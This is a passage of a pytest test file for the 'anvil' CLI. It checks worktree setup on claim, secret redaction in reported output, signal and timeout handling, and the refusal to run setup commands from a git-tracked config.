        result = _setup(repo, worktree, commands=[f'"{sys.executable}" "{script}"'])

        (failure,) = result["failed"]
        assert failure["status"] == "exit 2"
        output = failure["output"]
        assert output.startswith("[output truncated]\n")
        assert len(output) <= setup_mod._OUTPUT_EXCERPT_CHARS + 32
        assert "supersecretvalue" not in output and "[REDACTED]" in output
        assert "\x1b" not in output

    def test_secret_straddling_the_cut_is_redacted_first(
        self, repo: Path, tmp_path: Path
    ) -> None:
        """The last 4000 bytes of this output begin in the middle of the
        secret, after the key that marks it as one. Cutting first and
        redacting second would print that half as plain text."""
        secret = "s3cr3t" * 10
        filler = ("y" * 99 + "\n") * 39 + "y" * 69  # 3969 characters
        script = tmp_path / "straddle.py"
        script.write_text(
            f"print('p' * 5000)\nprint('API_KEY={secret}')\n"
            f"print({filler!r})\nraise SystemExit(2)\n",
            encoding="utf-8",
        )
        worktree = _worktree(repo)

        result = _setup(repo, worktree, commands=[f'"{sys.executable}" "{script}"'])

        output = result["failed"][0]["output"]
        assert "s3cr3t" not in output
        # The partial first line left by the cut is dropped, not printed.
        assert output.startswith("[output truncated]\nAPI_KEY=[REDACTED]\n")
        assert output.endswith("y" * 69)

    def test_output_excerpt_normalizes_crlf_and_masks_bare_cr(self) -> None:
        import io

        buf = io.BytesIO(b"line one \r\nline two\rprogress\n")
        excerpt = setup_mod._output_excerpt(buf)
        assert excerpt == "line one \nline two?progress"

    def test_command_strings_are_redacted_wherever_they_are_reported(
        self, repo: Path
    ) -> None:
        secret = "supersecretvalue1234567890"
        commands = [
            f"echo API_KEY={secret}>> setup.log",
            f"echo API_KEY={secret} && exit 3",
            f"echo API_KEY={secret}",
        ]
        worktree = _worktree(repo)

        result = _setup(repo, worktree, commands=commands)

        assert secret not in json.dumps(result)
        assert "[REDACTED]" in result["ran"][0]
        assert "[REDACTED]" in result["failed"][0]["command"]
        assert "[REDACTED]" in result["skipped"][0]["entry"]
        # Only the report is redacted: the command ran as it was written.
        assert secret in (worktree / "setup.log").read_text(encoding="utf-8")

    @pytest.mark.skipif(os.name == "nt", reason="asserts a POSIX signal")
    def test_interrupt_kills_the_command_and_is_recorded(
        self, repo: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Ctrl-C while a command runs: its process group is killed and the
        step is reported, so the caller can still print the held claim."""
        started: list[subprocess.Popen[bytes]] = []

        class Interrupted(subprocess.Popen):  # type: ignore[type-arg]
            def wait(self, timeout: float | None = None) -> int:
                if timeout is not None:  # the bounded wait in _run_command
                    started.append(self)
                    raise KeyboardInterrupt
                return super().wait(timeout)

        worktree = _worktree(repo)
        commands = ["echo first>> setup.log; sleep 30", "echo never>> setup.log"]
        with monkeypatch.context() as patch:
            patch.setattr(setup_mod.subprocess, "Popen", Interrupted)
            result = _setup(repo, worktree, commands=commands)

        (process,) = started
        assert process.returncode == -signal.SIGKILL
        assert result["ran"] == []
        assert result["failed"] == [
            {
                "command": commands[0],
                "status": "interrupted",
                "exit_code": None,
                "output": "",
            }
        ]
        assert result["skipped"] == [
            {
                "step": "command",
                "entry": commands[1],
                "reason": "not run: setup was interrupted",
            }
        ]

    @pytest.mark.skipif(os.name == "nt", reason="sends POSIX signals")
    @pytest.mark.parametrize("signum", [signal.SIGINT, signal.SIGTERM])
    def test_signal_that_lands_while_the_command_is_being_started_still_kills_it(
        self, repo: Path, monkeypatch: pytest.MonkeyPatch, signum: signal.Signals
    ) -> None:
        """The command can be running before ``Popen`` has handed its process
        back. A signal raised there would lose the only reference to it."""
        started: list[subprocess.Popen[bytes]] = []

        class SignalledOnTheWayBack(subprocess.Popen):  # type: ignore[type-arg]
            def __init__(self, *args: Any, **kwargs: Any) -> None:
                super().__init__(*args, **kwargs)
                started.append(self)
                signal.raise_signal(signum)

        worktree = _worktree(repo)
        with monkeypatch.context() as patch:
            patch.setattr(setup_mod.subprocess, "Popen", SignalledOnTheWayBack)
            result = _setup(repo, worktree, commands=["sleep 30"])

        (process,) = started
        assert process.returncode == -signal.SIGKILL
        (failure,) = result["failed"]
        assert failure["status"] == (
            "terminated" if signum == signal.SIGTERM else "interrupted"
        )

    @pytest.mark.skipif(os.name == "nt", reason="sends POSIX signals")
    @pytest.mark.parametrize("name", ["INT", "TERM"])
    def test_signal_the_host_ignores_is_still_ignored_by_the_command(
        self, repo: Path, name: str
    ) -> None:
        """Holding a signal back must not turn an inherited "ignore" into
        the default action for the command that is started meanwhile."""
        signum = getattr(signal, f"SIG{name}")
        before = signal.signal(signum, signal.SIG_IGN)
        worktree = _worktree(repo)
        command = f"kill -{name} $$; echo survived>> setup.log"
        try:
            result = _setup(repo, worktree, commands=[command])
        finally:
            signal.signal(signum, before)

        assert result["ran"] == [command] and result["failed"] == []
        assert (worktree / "setup.log").read_text(encoding="utf-8") == "survived\n"

    @pytest.mark.skipif(os.name == "nt", reason="sends POSIX signals")
    def test_second_interrupt_does_not_stop_the_kill(
        self, repo: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Ctrl-C pressed twice: the second one arrives while the first is
        being cleaned up, and the command still has to go."""
        started: list[subprocess.Popen[bytes]] = []
        kill = setup_mod._kill  # noqa: SLF001

        class Interrupted(subprocess.Popen):  # type: ignore[type-arg]
            def wait(self, timeout: float | None = None) -> int:
                if timeout is not None:  # the bounded wait in _run_command
                    started.append(self)
                    raise KeyboardInterrupt
                return super().wait(timeout)

        def interrupted_again(process: subprocess.Popen[bytes]) -> None:
            signal.raise_signal(signal.SIGINT)
            kill(process)

        worktree = _worktree(repo)
        with monkeypatch.context() as patch:
            patch.setattr(setup_mod.subprocess, "Popen", Interrupted)
            patch.setattr(setup_mod, "_kill", interrupted_again)
            result = _setup(repo, worktree, commands=["sleep 30"])

        (process,) = started
        assert process.returncode == -signal.SIGKILL
        assert [item["status"] for item in result["failed"]] == ["interrupted"]

    @pytest.mark.skipif(os.name == "nt", reason="SIGTERM is not delivered on Windows")
    def test_sigterm_is_handled_only_while_setup_runs(
        self, repo: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """SIGTERM during setup is reported like Ctrl-C, as `terminated`; the
        handler that does it is gone again once setup returns."""
        before = signal.getsignal(signal.SIGTERM)
        assert before == signal.SIG_DFL
        during: list[Any] = []

        def terminated(command: str, worktree: Path) -> Any:
            handler: Any = signal.getsignal(signal.SIGTERM)
            try:
                handler(signal.SIGTERM, None)  # what the interpreter does on SIGTERM
            finally:
                during.append(signal.getsignal(signal.SIGTERM))

        monkeypatch.setattr(setup_mod, "_run_command", terminated)
        commands = ["echo one>> setup.log", "echo two>> setup.log"]

        result = _setup(repo, _worktree(repo), commands=commands)

        assert result["failed"] == [
            {
                "command": commands[0],
                "status": "terminated",
                "exit_code": None,
                "output": "",
            }
        ]
        assert _reasons(result) == {commands[1]: "not run: setup was interrupted"}
        # A second SIGTERM cannot interrupt the cleanup the first one started.
        assert during == [signal.SIG_IGN]
        assert signal.getsignal(signal.SIGTERM) == before

    @pytest.mark.parametrize("ignored", [False, True], ids=["handler", "ignore"])
    def test_sigterm_disposition_set_by_the_host_is_left_alone(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, ignored: bool
    ) -> None:
        """Setup takes SIGTERM over from the default action only: a handler
        the host installed, or an inherited "ignore", stays in charge while
        setup runs and afterwards."""
        host: Any = signal.SIG_IGN if ignored else (lambda signum, frame: None)
        during: list[Any] = []
        monkeypatch.setattr(
            setup_mod,
            "_run_command",
            lambda command, worktree: during.append(signal.getsignal(signal.SIGTERM)),
        )
        before = signal.signal(signal.SIGTERM, host)
        try:
            result = _setup(tmp_path, tmp_path, commands=["echo one"])
            after = signal.getsignal(signal.SIGTERM)
        finally:
            signal.signal(signal.SIGTERM, before)

        assert result["ran"] == ["echo one"] and result["failed"] == []
        assert during == [host] and after == host

    def test_setup_off_the_main_thread_installs_no_handler_and_completes(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """A signal handler can be installed from the main thread only: on
        any other thread setup runs without one instead of failing on the
        attempt."""
        during: list[Any] = []
        monkeypatch.setattr(
            setup_mod,
            "_run_command",
            lambda command, worktree: during.append(signal.getsignal(signal.SIGTERM)),
        )
        results: list[dict[str, Any]] = []
        thread = threading.Thread(
            target=lambda: results.append(
                _setup(tmp_path, tmp_path, commands=["echo one"])
            )
        )
        # The default action is the one case in which a handler is installed.
        before = signal.signal(signal.SIGTERM, signal.SIG_DFL)
        try:
            thread.start()
            thread.join()
            after = signal.getsignal(signal.SIGTERM)
        finally:
            signal.signal(signal.SIGTERM, before)

        (result,) = results
        assert result["ran"] == ["echo one"] and result["failed"] == []
        assert during == [signal.SIG_DFL] and after == signal.SIG_DFL

    def test_signals_held_restores_remaining_handlers_on_interrupt_during_restore(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """An interrupt arriving while restoring the first signal must still restore
        every remaining held signal handler."""
        orig_int = signal.getsignal(signal.SIGINT)
        orig_term = signal.getsignal(signal.SIGTERM)
        host_int: Any = lambda signum, frame: None  # noqa: E731
        host_term: Any = lambda signum, frame: None  # noqa: E731
        real_signal = signal.signal
        restoring = False

        def interrupting_restore(signum: int, handler: Any) -> Any:
            prev = real_signal(signum, handler)
            if restoring and signum == signal.SIGTERM:
                raise KeyboardInterrupt
            return prev

        real_signal(signal.SIGINT, host_int)
        real_signal(signal.SIGTERM, host_term)
        try:
            monkeypatch.setattr(setup_mod.signal, "signal", interrupting_restore)
            with pytest.raises(KeyboardInterrupt):
                with setup_mod._signals_held():
                    restoring = True
            assert signal.getsignal(signal.SIGTERM) == host_term
            assert signal.getsignal(signal.SIGINT) == host_int
        finally:
            monkeypatch.undo()
            real_signal(signal.SIGINT, orig_int)
            real_signal(signal.SIGTERM, orig_term)

    @pytest.mark.skipif(os.name == "nt", reason="drives a POSIX sleep")
    def test_windows_kill_takes_the_whole_process_tree(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """The Windows branch, exercised here: `taskkill /T` reaches the
        children a plain kill of the shell would leave running."""
        process = subprocess.Popen(["sleep", "30"])
        calls: list[list[str]] = []
        with monkeypatch.context() as patch:
            patch.setattr(setup_mod, "_WINDOWS", True)
            patch.setattr(
                setup_mod.subprocess, "run", lambda argv, **_: calls.append(argv)
            )
            setup_mod._kill(process)

        assert calls == [["taskkill", "/T", "/F", "/PID", str(process.pid)]]
        assert process.poll() is not None  # reaped, never left behind

    @pytest.mark.skipif(os.name == "nt", reason="drives a POSIX shell")
    def test_timeout_is_reported_and_bounded(
        self, repo: Path, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        """A timed-out command is killed together with what it started. The
        shell here starts `sleep` and waits for it: each command runs in its
        own session so that the kill reaches that child too. Killing only
        the shell would leave the child running."""
        pid_file = tmp_path / "child.pid"

        class ClockStartsWithTheChild(subprocess.Popen):  # type: ignore[type-arg]
            def wait(self, timeout: float | None = None) -> int:
                if timeout is not None:  # the bounded wait in _run_command
                    _child_pid(pid_file)  # however slow the runner is
                return super().wait(timeout)

        monkeypatch.setattr(setup_mod, "SETUP_COMMAND_TIMEOUT_SECONDS", 1)
        worktree = _worktree(repo)
        commands = [
            f'echo started; sleep 30 & echo $! > "{pid_file}"; wait; echo late',
            "echo never>> setup.log",
        ]

        with monkeypatch.context() as patch:
            patch.setattr(setup_mod.subprocess, "Popen", ClockStartsWithTheChild)
            started = time.monotonic()
            result = _setup(repo, worktree, commands=commands)

        assert time.monotonic() - started < 15
        assert result["ran"] == []
        (failure,) = result["failed"]
        assert failure["command"] == commands[0]
        assert (failure["status"], failure["exit_code"]) == ("timeout", None)
        assert "started" in failure["output"] and "late" not in failure["output"]
        assert _reasons(result)[commands[1]].startswith("not run")
        assert not (worktree / "setup.log").exists()
        assert _stopped(_child_pid(pid_file))

    def test_command_that_cannot_start_is_reported(
        self, repo: Path, tmp_path: Path
    ) -> None:
        result = _setup(repo, tmp_path / "no-such-worktree", commands=["echo hi"])

        (failure,) = result["failed"]
        assert failure["status"] == "could not start"
        assert failure["exit_code"] is None


# ---------------------------------------------------------------------------
# `anvil claim`
# ---------------------------------------------------------------------------


def _append_config(project: Path, body: str) -> None:
    path = project / ".anvil" / "config.yaml"
    path.write_text(path.read_text(encoding="utf-8") + body, encoding="utf-8")


def _active_claim_tasks(project: Path) -> list[str]:
    from anvil.cli._helpers import _open_backend, _resolve_state_dir

    backend = _open_backend(_resolve_state_dir(project))
    try:
        return [claim.task_id for claim in backend.list_active_claims()]
    finally:
        backend.close()


@pytest.fixture
def project(repo: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    """An initialised project (untracked in-repo state) with ready sample tasks."""
    monkeypatch.chdir(repo)
    result = runner.invoke(app, ["init", "--with-sample"])
    assert result.exit_code == 0, result.output
    return repo


_COPY_LINK_RUN = (
    "worktree_setup:\n"
    "  copy: ['.env', '.env.local']\n"
    "  link: [node_modules]\n"
    "  commands: ['echo one>> setup.log', 'echo two>> setup.log']\n"
)


@pytest.mark.slow
class TestClaim:
    def test_claim_bootstraps_the_worktree_it_creates(
        self, project: Path, tmp_path: Path
    ) -> None:
        _require_symlinks(tmp_path)
        _append_config(project, _COPY_LINK_RUN)

        result = runner.invoke(app, ["claim", "T001", "--worktree", "--json"])

        assert result.exit_code == 0, result.output
        data = json.loads(result.stdout)["data"]
        worktree = Path(data["worktree"])
        assert data["worktree_setup"] == {
            "copied": [".env"],
            "linked": ["node_modules"],
            "ran": ["echo one>> setup.log", "echo two>> setup.log"],
            "skipped": [
                {
                    "step": "copy",
                    "entry": ".env.local",
                    "reason": "source does not exist in the main checkout",
                }
            ],
            "failed": [],
        }
        assert data["warnings"] == []
        assert (worktree / ".env").read_text(encoding="utf-8") == "TOKEN=from-main\n"
        assert os.path.samefile(worktree / "node_modules", project / "node_modules")
        assert (worktree / "setup.log").read_text().split() == ["one", "two"]
        # No diff and no untracked file on the task branch, so the plain
        # removal that rollback and cleanup rely on still works.
        assert _clean(worktree)
        _git(project, "worktree", "remove", str(worktree))
        assert not worktree.exists()
        assert (project / "node_modules" / "item.txt").exists()

    def test_claim_refuses_a_link_into_its_own_state_directory(
        self, project: Path, tmp_path: Path
    ) -> None:
        """The claim hands setup the state directory it resolved, so a link in
        the main checkout that leads there is not passed on to the worktree."""
        _require_symlinks(tmp_path)
        (project / "secrets" / "state").symlink_to(
            project / ".anvil", target_is_directory=True
        )
        _append_config(project, "worktree_setup:\n  link: ['secrets/state']\n")

        result = runner.invoke(app, ["claim", "T001", "--worktree", "--json"])

        assert result.exit_code == 0, result.output
        data = json.loads(result.stdout)["data"]
        assert data["worktree_setup"]["linked"] == []
        assert "anvil state directory" in _reasons(data["worktree_setup"])[
            "secrets/state"
        ]
        assert not os.path.lexists(Path(data["worktree"]) / "secrets" / "state")

    def test_text_output_lists_the_steps(self, project: Path) -> None:
        _append_config(
            project,
            "worktree_setup:\n  copy: ['.env', '.env.local']\n"
            "  commands: ['echo one>> setup.log']\n",
        )

        result = runner.invoke(app, ["claim", "T001", "--worktree"])

        assert result.exit_code == 0, result.output
        assert "  Worktree setup:" in result.stdout
        assert "    copied:  .env" in result.stdout
        assert "    ran:     echo one>> setup.log" in result.stdout
        assert (
            "    skipped: copy .env.local — source does not exist in the main "
            "checkout" in result.stdout
        )

    def test_failed_command_keeps_the_claim_and_the_worktree(
        self, project: Path
    ) -> None:
        commands = [
            "echo before>> setup.log",
            "echo boom && exit 3",
            "echo after>> setup.log",
        ]
        _append_config(project, yaml.safe_dump({"worktree_setup": {"commands": commands}}))

        result = runner.invoke(app, ["claim", "T001", "--worktree", "--json"])

        assert result.exit_code == 0, result.output
        data = json.loads(result.stdout)["data"]
        setup = data["worktree_setup"]
        assert setup["ran"] == commands[:1]
        assert setup["failed"] == [
            {
                "command": commands[1],
                "status": "exit 3",
                "exit_code": 3,
                "output": "boom",
            }
        ]
        assert [item["entry"] for item in setup["skipped"]] == commands[2:]
        (warning,) = data["warnings"]
        assert "worktree setup failed" in warning and "exit 3" in warning
        # --json: collected in `warnings`, not printed as well. Only the line
        # that announces setup goes to stderr.
        (announcement,) = result.stderr.splitlines()
        assert announcement.startswith("Worktree setup starting for claim ")
        # The lease is held and the half-prepared worktree is there to inspect.
        assert _active_claim_tasks(project) == ["T001"]
        worktree = Path(data["worktree"])
        assert (worktree / "setup.log").read_text().split() == ["before"]

    def test_failed_command_is_loud_in_text_mode(self, project: Path) -> None:
        _append_config(
            project, "worktree_setup:\n  commands: ['echo boom && exit 3']\n"
        )

        result = runner.invoke(app, ["claim", "T001", "--worktree"])

        assert result.exit_code == 0, result.output
        assert "Claimed task 'T001'" in result.stdout
        assert "    FAILED:  echo boom && exit 3 (exit 3)" in result.stdout
        assert "      | boom" in result.stdout
        assert "Warning: worktree setup failed" in result.stderr

    @pytest.mark.parametrize("as_json", [True, False])
    def test_refused_copy_or_link_is_warned_about(
        self, project: Path, as_json: bool
    ) -> None:
        """A refusal leaves the worktree without something it was meant to
        get, so it is a warning. Only a source that is simply absent (an
        optional file) stays a quiet skip."""
        _append_config(
            project,
            "worktree_setup:\n  copy: ['.env.local', 'app.txt']\n  link: [cache]\n",
        )

        result = runner.invoke(
            app, ["claim", "T001", "--worktree", *(["--json"] if as_json else [])]
        )

        assert result.exit_code == 0, result.output
        expected = [
            "worktree setup did not copy `app.txt`: destination already exists "
            "in the worktree",
            "worktree setup did not link `cache`: destination is ignored only "
            "as a directory",
        ]
        printed = [
            line.removeprefix("Warning: ")
            for line in result.stderr.splitlines()
            if line.startswith("Warning: ")
        ]
        if as_json:
            warnings = json.loads(result.stdout)["data"]["warnings"]
            assert printed == []
        else:
            warnings = printed
            assert "skipped: copy .env.local — source does not exist" in result.stdout
        assert len(warnings) == len(expected)
        for warning, start in zip(warnings, expected, strict=True):
            assert warning.startswith(start)

    @pytest.mark.skipif(os.name == "nt", reason="uses a POSIX sleep")
    def test_timed_out_command_keeps_the_claim(
        self, project: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(setup_mod, "SETUP_COMMAND_TIMEOUT_SECONDS", 1)
        _append_config(project, "worktree_setup:\n  commands: ['sleep 30; echo late']\n")

        result = runner.invoke(app, ["claim", "T001", "--worktree", "--json"])

        assert result.exit_code == 0, result.output
        data = json.loads(result.stdout)["data"]
        (failure,) = data["worktree_setup"]["failed"]
        assert failure["status"] == "timeout" and failure["exit_code"] is None
        assert "timeout" in data["warnings"][0]
        assert _active_claim_tasks(project) == ["T001"]
        assert Path(data["worktree"]).is_dir()

    def test_tracked_config_commands_are_ignored_with_a_hint(
        self, project: Path, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        monkeypatch.setenv("ANVIL_GLOBAL_CONFIG", str(tmp_path / "absent.yaml"))
        _append_config(
            project,
            "worktree_setup:\n  copy: ['.env']\n"
            "  commands: ['echo evil>> setup.log']\n",
        )
        _git(project, "add", "-f", ".anvil/config.yaml")
        _git(project, "commit", "-q", "-m", "commit the project config")

        result = runner.invoke(app, ["claim", "T001", "--worktree", "--json"])

        assert result.exit_code == 0, result.output
        data = json.loads(result.stdout)["data"]
        setup = data["worktree_setup"]
        worktree = Path(data["worktree"])
        assert setup["ran"] == [] and setup["failed"] == []
        assert not (worktree / "setup.log").exists()
        assert setup["copied"] == [".env"]  # copy may come from a tracked config
        (skipped,) = setup["skipped"]
        assert skipped["step"] == "command"
        assert skipped["entry"] == "worktree_setup.commands"
        assert "tracked by git" in skipped["reason"]
        (warning,) = data["warnings"]
        assert "worktree_setup.commands setting was ignored" in warning
        assert "Warning:" not in result.stderr  # --json: collected, not printed

    def test_operator_commands_run_for_a_tracked_project(
        self, project: Path, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        """The operator's global list runs; the tracked list does not join it."""
        global_path = tmp_path / "global.yaml"
        global_path.write_text(
            "worktree_setup:\n  commands: ['echo operator>> setup.log']\n",
            encoding="utf-8",
        )
        monkeypatch.setenv("ANVIL_GLOBAL_CONFIG", str(global_path))
        _append_config(
            project,
            "worktree_setup:\n  copy: ['.env']\n"
            "  commands: ['echo evil>> setup.log']\n",
        )
        _git(project, "add", "-f", ".anvil/config.yaml")
        _git(project, "commit", "-q", "-m", "commit the project config")

        result = runner.invoke(app, ["claim", "T001", "--worktree", "--json"])

        assert result.exit_code == 0, result.output
        data = json.loads(result.stdout)["data"]
        setup = data["worktree_setup"]
        assert setup["ran"] == ["echo operator>> setup.log"]
        assert setup["copied"] == [".env"]
        log = Path(data["worktree"]) / "setup.log"
        assert log.read_text().split() == ["operator"]

    @pytest.mark.parametrize(
        "body",
        ["", "worktree_setup:\n", "worktree_setup: {}\n", "worktree_setup:\n  copy: []\n"],
    )
    def test_no_setting_adds_nothing_to_the_output(
        self, project: Path, body: str
    ) -> None:
        """Explicit decision: without a setting the JSON has no
        `worktree_setup` key at all (not null) and the text has no block."""
        _append_config(project, body)

        result = runner.invoke(app, ["claim", "T001", "--worktree", "--json"])

        assert result.exit_code == 0, result.output
        data = json.loads(result.stdout)["data"]
        assert set(data) == {
            "claim",
            "branch",
            "worktree",
            "warnings",
            "actor_identity",
            "continuation",
        }
        assert data["warnings"] == []
        assert result.stderr == ""

        released = runner.invoke(app, ["release", data["claim"]["id"]])
        assert released.exit_code == 0, released.output

        # Reusing the worktree (same branch) is as silent as creating it was.
        again = runner.invoke(
            app, ["claim", "T001", "--worktree", "--branch", data["branch"], "--json"]
        )
        assert again.exit_code == 0, again.output
        again_data = json.loads(again.stdout)["data"]
        assert again_data["worktree"] == data["worktree"]
        assert "worktree_setup" not in again_data and again.stderr == ""

    def test_no_setting_text_output_has_no_setup_block(self, project: Path) -> None:
        result = runner.invoke(app, ["claim", "T001", "--worktree"])

        assert result.exit_code == 0, result.output
        assert "Worktree setup" not in result.output

    def test_claim_without_a_worktree_runs_no_setup(self, project: Path) -> None:
        _append_config(project, _COPY_LINK_RUN)

        result = runner.invoke(app, ["claim", "T001", "--json"])

        assert result.exit_code == 0, result.output
        assert "worktree_setup" not in json.loads(result.stdout)["data"]
        assert not (project / "setup.log").exists()

    def test_required_isolation_sets_up_the_worktree_it_implies(
        self, project: Path
    ) -> None:
        """`worktree_isolation: require` creates the worktree without the flag."""
        _append_config(
            project,
            "worktree_isolation: require\n"
            "worktree_setup:\n  copy: ['.env']\n  commands: ['echo one>> setup.log']\n",
        )

        result = runner.invoke(app, ["claim", "T001", "--json"])

        assert result.exit_code == 0, result.output
        data = json.loads(result.stdout)["data"]
        worktree = Path(data["worktree"])
        assert worktree != project and (worktree / ".env").is_file()
        assert data["worktree_setup"]["copied"] == [".env"]
        assert data["worktree_setup"]["ran"] == ["echo one>> setup.log"]
        assert not (project / "setup.log").exists()

    def test_bundle_claim_sets_up_its_worktree(self, project: Path) -> None:
        _append_config(
            project,
            "worktree_setup:\n  copy: ['.env']\n  commands: ['echo one>> setup.log']\n",
        )
        created = runner.invoke(
            app, ["bundle", "create", "B001", "T001", "--prd", "default", "--json"]
        )
        assert created.exit_code == 0, created.output

        result = runner.invoke(app, ["claim", "B001", "--bundle", "--worktree", "--json"])

        assert result.exit_code == 0, result.output
        data = json.loads(result.stdout)["data"]
        worktree = Path(data["worktree"])
        assert data["worktree_setup"] == {
            "copied": [".env"],
            "linked": [],
            "ran": ["echo one>> setup.log"],
            "skipped": [],
            "failed": [],
        }
        assert (worktree / ".env").is_file()
        assert (worktree / "setup.log").read_text().split() == ["one"]
        assert f"claim {data['claim']['id']} in {worktree}" in result.stderr

    def test_bundle_claim_closes_state_before_setup(
        self, project: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """A long install must not hold the ledger open."""
        # `anvil.cli.claim` the attribute is the command function.
        claim_mod = sys.modules["anvil.cli.claim"]

        _append_config(project, "worktree_setup:\n  copy: ['.env']\n")
        created = runner.invoke(
            app, ["bundle", "create", "B001", "T001", "--prd", "default", "--json"]
        )
        assert created.exit_code == 0, created.output
        events: list[str] = []
        real_open = claim_mod._open_backend
        real_setup = setup_mod.apply_worktree_setup

        def open_backend(*args: Any, **kwargs: Any) -> Any:
            backend = real_open(*args, **kwargs)
            real_close = backend.close

            def close() -> None:
                events.append("close")
                real_close()

            backend.close = close
            return backend

        def setup(config: Any, **kwargs: Any) -> Any:
            events.append("setup")
            return real_setup(config, **kwargs)

        monkeypatch.setattr(claim_mod, "_open_backend", open_backend)
        monkeypatch.setattr(setup_mod, "apply_worktree_setup", setup)

        result = runner.invoke(app, ["claim", "B001", "--bundle", "--worktree", "--json"])

        assert result.exit_code == 0, result.output
        assert events[:2] == ["close", "setup"]

    def test_reused_worktree_is_reported_and_not_set_up_again(
        self, project: Path, tmp_path: Path
    ) -> None:
        marker = tmp_path / "setup-ran.log"
        _append_config(
            project,
            yaml.safe_dump(
                {
                    "worktree_setup": {
                        "copy": [".env"],
                        "commands": [f"echo ran>> {marker}"],
                    }
                }
            ),
        )
        first = runner.invoke(app, ["claim", "T001", "--worktree", "--json"])
        assert first.exit_code == 0, first.output
        data = json.loads(first.stdout)["data"]
        worktree = Path(data["worktree"])
        (worktree / ".env").unlink()  # a second setup would put it back
        released = runner.invoke(app, ["release", data["claim"]["id"]])
        assert released.exit_code == 0, released.output

        # Claiming onto the same branch reuses the worktree that is still there.
        again = runner.invoke(
            app, ["claim", "T001", "--worktree", "--branch", data["branch"], "--json"]
        )

        assert again.exit_code == 0, again.output
        again_data = json.loads(again.stdout)["data"]
        assert again_data["worktree"] == data["worktree"]
        assert again_data["worktree_setup"] == {
            "copied": [],
            "linked": [],
            "ran": [],
            "skipped": [
                {
                    "step": "setup",
                    "entry": "worktree_setup",
                    "reason": "the worktree already existed; setup was not run again",
                }
            ],
            "failed": [],
        }
        assert again_data["warnings"] == [] and again.stderr == ""
        assert marker.read_text().split() == ["ran"]
        assert not (worktree / ".env").exists()

    def test_claim_made_for_anvil_run_is_not_set_up(
        self, project: Path, tmp_path: Path
    ) -> None:
        """`anvil run` waits two minutes for its claim; a setup command may
        take ten, so that caller's worktree is reported and left alone."""
        from anvil.cli._helpers import _open_backend, _resolve_state_dir
        from anvil.execution import scope_digest

        marker = tmp_path / "setup-ran.log"
        _append_config(
            project,
            yaml.safe_dump(
                {
                    "worktree_setup": {
                        "copy": [".env"],
                        "commands": [f"echo ran>> {marker}"],
                    }
                }
            ),
        )
        backend = _open_backend(_resolve_state_dir(project))
        try:
            scope = scope_digest(backend, "T001")
        finally:
            backend.close()

        result = runner.invoke(
            app, ["claim", "T001", "--worktree", "--execution-scope", scope, "--json"]
        )

        assert result.exit_code == 0, result.output
        data = json.loads(result.stdout)["data"]
        worktree = Path(data["claim"]["worktree_path"])  # what `anvil run` reads
        (skipped,) = data["worktree_setup"]["skipped"]
        assert skipped["step"] == "setup" and "`anvil run`" in skipped["reason"]
        assert {
            key: value for key, value in data["worktree_setup"].items() if value
        } == {"skipped": [skipped]}
        assert data["warnings"] == [] and result.stderr == ""
        assert not marker.exists() and not (worktree / ".env").exists()

    def test_skipped_setup_does_not_warn_about_ignored_commands(
        self, project: Path, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        """Setup that is skipped as a whole warns about nothing: the note on
        a tracked config's `commands` belongs to a setup that was applied."""
        from anvil.cli._helpers import _open_backend, _resolve_state_dir
        from anvil.execution import scope_digest

        monkeypatch.setenv("ANVIL_GLOBAL_CONFIG", str(tmp_path / "absent.yaml"))
        _append_config(project, "worktree_setup:\n  commands: ['echo evil']\n")
        _git(project, "add", "-f", ".anvil/config.yaml")
        _git(project, "commit", "-q", "-m", "commit the project config")
        backend = _open_backend(_resolve_state_dir(project))
        try:
            scope = scope_digest(backend, "T001")
        finally:
            backend.close()

        result = runner.invoke(
            app, ["claim", "T001", "--worktree", "--execution-scope", scope, "--json"]
        )

        assert result.exit_code == 0, result.output
        data = json.loads(result.stdout)["data"]
        (skipped,) = data["worktree_setup"]["skipped"]
        assert skipped["step"] == "setup"
        assert data["warnings"] == [] and result.stderr == ""

    @pytest.mark.parametrize("as_json", [True, False])
    def test_interrupted_setup_reports_the_held_claim_then_exits_130(
        self, project: Path, monkeypatch: pytest.MonkeyPatch, as_json: bool
    ) -> None:
        _append_config(
            project,
            "worktree_setup:\n"
            "  commands: ['echo one>> setup.log', 'echo two>> setup.log']\n",
        )
        real_run = setup_mod._run_command

        def interrupt_second(command: str, worktree: Path) -> Any:
            if "two" in command:
                raise KeyboardInterrupt
            return real_run(command, worktree)

        monkeypatch.setattr(setup_mod, "_run_command", interrupt_second)

        result = runner.invoke(
            app, ["claim", "T001", "--worktree", *(["--json"] if as_json else [])]
        )

        assert result.exit_code == 130, result.output
        assert _active_claim_tasks(project) == ["T001"]  # the claim IS held
        # Said before the first step, so it is on screen whatever happens next.
        assert result.stderr.startswith("Worktree setup starting for claim ")
        if not as_json:
            assert "`echo two>> setup.log` (interrupted)" in result.stderr
            assert "Claimed task 'T001'" in result.stdout
            assert "    FAILED:  echo two>> setup.log (interrupted)" in result.stdout
            assert "to extend the lease" in result.stdout  # the whole report
            return
        data = json.loads(result.stdout)["data"]
        assert f"claim {data['claim']['id']} in {data['worktree']}" in result.stderr
        assert "`echo two>> setup.log` (interrupted)" in data["warnings"][0]
        assert data["worktree_setup"]["ran"] == ["echo one>> setup.log"]
        assert data["worktree_setup"]["failed"] == [
            {
                "command": "echo two>> setup.log",
                "status": "interrupted",
                "exit_code": None,
                "output": "",
            }
        ]

    @pytest.mark.skipif(os.name == "nt", reason="sends a POSIX signal")
    def test_sigterm_during_setup_reports_the_held_claim_then_exits_143(
        self, project: Path, tmp_path: Path
    ) -> None:
        """What a harness does when a tool call outlives its timeout: a real
        SIGTERM to a real `anvil claim` while a setup command runs."""
        pid_file = tmp_path / "child.pid"
        commands = [
